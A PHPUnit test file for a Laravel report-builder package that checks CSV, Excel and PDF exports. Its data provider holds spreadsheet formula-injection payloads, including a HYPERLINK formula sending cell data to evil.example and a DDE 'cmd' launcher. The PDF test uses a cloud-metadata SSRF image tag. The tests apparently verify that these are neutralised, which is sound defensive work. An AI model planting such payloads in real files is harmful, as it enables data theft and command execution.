<?php

namespace OakStack\LaravelReportBuilder\Tests;

use Illuminate\Support\Facades\DB;
use InvalidArgumentException;
use OakStack\LaravelReportBuilder\Aggregates\SumAggregate;
use OakStack\LaravelReportBuilder\Exceptions\ReportException;
use OakStack\LaravelReportBuilder\Export\CsvWriter;
use OakStack\LaravelReportBuilder\ReportBuilder;
use OakStack\LaravelReportBuilder\Tests\Shop\SalesOrder;
use OpenSpout\Reader\XLSX\Reader;
use PHPUnit\Framework\Attributes\DataProvider;

class ExportTest extends TestCase
{
    private string $file;

    protected function setUp(): void
    {
        parent::setUp();
        $this->file = tempnam(sys_get_temp_dir(), 'test');
    }

    protected function tearDown(): void
    {
        @unlink($this->file);
        parent::tearDown();
    }

    public function test_csv(): void
    {
        $this->order('SO-1', '-10.50', 'shipped', ['paid' => true]);
        $this->order('ส้ม; "fresh"', '1', 'pending');

        $rows = $this->report()->writeTo($this->file, 'csv');

        $this->assertSame(2, $rows);
        $this->assertSame("\xEF\xBB\xBF".implode("\r\n", [
            'Status,"So Number","Total Amount",Paid,Revenue',
            'pending,"ส้ม; ""fresh""",1.00,0,',
            'pending,Subtotal,,,1.00',
            'shipped,SO-1,-10.50,1,',
            'shipped,Subtotal,,,-10.50',
            'Total,,,,-9.50',
            '',
        ]), file_get_contents($this->file));
    }

    #[DataProvider('cells')]
    public function test_no_csv_cell_becomes_a_formula(string $text, string $written): void
    {
        $this->assertSame($written, CsvWriter::cell($text));
    }

    public static function cells(): array
    {
        return [
            ['=1+1', "'=1+1"],
            ['=HYPERLINK("http://evil.example?"&A1,"open")', "'=HYPERLINK(\"http://evil.example?\"&A1,\"open\")"],
            ["+cmd|' /C calc'!A0", "'+cmd|' /C calc'!A0"],
            ['-2+3', "'-2+3"],
            ['@SUM(A1)', "'@SUM(A1)"],
            ["\t=1+1", "'\t=1+1"],
            ["\r=1", "'\r=1"],
            [' =1+1', "' =1+1"],
            ['＝1+1', "'＝1+1"],              // some Excel versions read the wide sign as well
            ["\xFF=1", '?=1'],                 // broken UTF-8 must not switch the check off
            ["=\xFF", "'=?"],
            ['+66812345678', "'+66812345678"],
            ['-5.20', '-5.20'],                // a plain number is harmless
            ["-5\n", "'-5\n"],
            ['a=b', 'a=b'],
            ['', ''],
        ];
    }

    public function test_a_backslash_does_not_open_the_cell(): void
    {
        $this->order('a\\","=1+1', '1');

        ReportBuilder::model(SalesOrder::class)->columns(['so_number', 'items'])->writeTo($this->file, 'csv');

        $this->assertStringContainsString("\"a\\\"\",\"\"=1+1\",1\r\n", file_get_contents($this->file));
    }

    public function test_excel_has_numbers_dates_and_text_but_no_formulas(): void
    {
        $this->order('=1+1', '1234.50', '0012', ['due_on' => '2026-03-31', 'created_at' => '2026-03-01 08:30:00', 'items' => 7]);
        $this->order("353\x01912", '2', '353912101234567890');

        ReportBuilder::model(SalesOrder::class)
            ->columns(['so_number' => '=heading', 'total_amount', 'status', 'due_on', 'created_at', 'items'])
            ->aggregate(SumAggregate::make('total_amount'))
            ->writeTo($this->file, 'excel');

        $rows = $this->readExcel();
        $this->assertSame(['=heading', 'Total Amount', 'Status', 'Due On', 'Created At', 'Items', 'Sum Total Amount'], $rows[0]);
        $this->assertSame(['=1+1', 1234.5, '0012'], array_slice($rows[1], 0, 3));
        $this->assertSame(['2026-03-31 00:00', '2026-03-01 08:30', 7], [$rows[1][3]->format('Y-m-d H:i'), $rows[1][4]->format('Y-m-d H:i'), $rows[1][5]]);
        $this->assertSame('353912101234567890', $rows[2][2]);
        $this->assertSame(['Total', 1236.5], [$rows[3][0], $rows[3][6]]);

        $sheet = file_get_contents('zip://'.$this->file.'#xl/worksheets/sheet1.xml');
        $this->assertStringNotContainsString('<f', $sheet);
        $this->assertNotFalse(simplexml_load_string($sheet), 'A control character broke the file.');
    }

    public function test_excel_keeps_the_digits_it_cannot_calculate_with(): void
    {
        $this->order('SO-1', '9007199254740993.10', more: ['id' => 353912101234567890]);

        ReportBuilder::model(SalesOrder::class)->columns(['id', 'total_amount'])->writeTo($this->file, 'excel');

        [$id, $amount] = $this->readExcel()[1];
        $this->assertSame('353912101234567890', $id);

        if (DB::getDriverName() !== 'sqlite') {   // which itself keeps decimals as floats
            $this->assertSame('9007199254740993.10', $amount);
        }
    }

    public function test_pdf(): void
    {
        $this->order('<img src="http://169.254.169.254/">', '1');

        $this->report()->writeTo($this->file, 'pdf', 'Orders <March>');

        $pdf = file_get_contents($this->file);
        $this->assertStringStartsWith('%PDF-', $pdf);
        $this->assertStringNotContainsString('/Subtype /Image', $pdf);

        $html = view('report-builder::pdf', ['title' => '<b>', 'headings' => ['<i>'], 'numeric' => [], 'lines' => [
            ['strong' => false, 'cells' => [['text' => '<script>', 'number' => false]]],
        ]])->render();
        $this->assertDoesNotMatchRegularExpression('/<(b|i|script)>/', $html);
    }

    public function test_a_pdf_that_would_not_fit_into_memory_is_refused(): void
    {
        config(['report-builder.pdf_max_lines' => 3]);
        $this->order('SO-1', '1');
        $this->report()->writeTo($this->file, 'pdf');   // one order, its subtotal and the total
        $this->order('SO-2', '1');

        try {
            $this->report()->writeTo($this->file, 'pdf');
            $this->fail('Four lines were accepted.');
        } catch (ReportException $e) {
            $this->assertStringContainsString('more than 3 lines', $e->getMessage());
        }

        $this->assertSame(2, SalesOrder::count(), 'The connection has to survive an export that stopped halfway.');
    }

    public function test_a_long_export_needs_little_memory_and_one_query(): void
    {
        foreach (range(1, 40) as $block) {
            SalesOrder::insert(array_map(fn (int $i) => [
                'so_number' => str_repeat('x', 200).($block * 500 + $i), 'total_amount' => 1, 'status' => 's'.($i % 7),
            ], range(1, 500)));
        }
        $this->report()->writeTo($this->file, 'csv');   // loads the classes
        $statements = [];
        DB::listen(function ($query) use (&$statements) {
            $statements[] = strtok($query->sql, ' ');
        });
        gc_collect_cycles();
        $before = memory_get_usage();
        memory_reset_peak_usage();

        $this->assertSame(20000, $this->report()->writeTo($this->file, 'csv'));

        $this->assertLessThan(3 * 1024 * 1024, memory_get_peak_usage() - $before);
        $this->assertCount(1, array_intersect($statements, ['select', 'declare']));
        $this->assertStringContainsString('Total,,,,20000.00', file_get_contents($this->file));

        if (DB::getDriverName() === 'pgsql') {   // the driver would hide its own memory from PHP
            $this->assertCount(41, array_keys($statements, 'fetch'));
        }
    }

    public function test_the_download_removes_its_file(): void
    {
        $this->order('SO-1', '1');

        $response = $this->report()->export('excel', 'orders-march');

        $this->assertSame('attachment; filename=orders-march.xlsx', $response->headers->get('Content-Disposition'));
        $path = $response->getFile()->getPathname();
        ob_start();
        $response->sendContent();
        $this->assertStringStartsWith('PK', ob_get_clean());
        $this->assertFileDoesNotExist($path);
    }

    public function test_an_unknown_format(): void
    {
        $this->expectException(InvalidArgumentException::class);

        $this->report()->writeTo($this->file, 'docx');
    }

    private function report(): ReportBuilder
    {
        return ReportBuilder::model(SalesOrder::class)
            ->columns(['so_number', 'total_amount', 'paid'])
            ->groupBy('status')
            ->aggregate(SumAggregate::make('total_amount', 'Revenue'));
    }

    private function readExcel(): array
    {
        $reader = new Reader;
        $reader->open($this->file);
        $rows = [];

        foreach ($reader->getSheetIterator() as $sheet) {
            foreach ($sheet->getRowIterator() as $row) {
                $rows[] = $row->toArray();
            }
        }
        $reader->close();

        return $rows;
    }
}
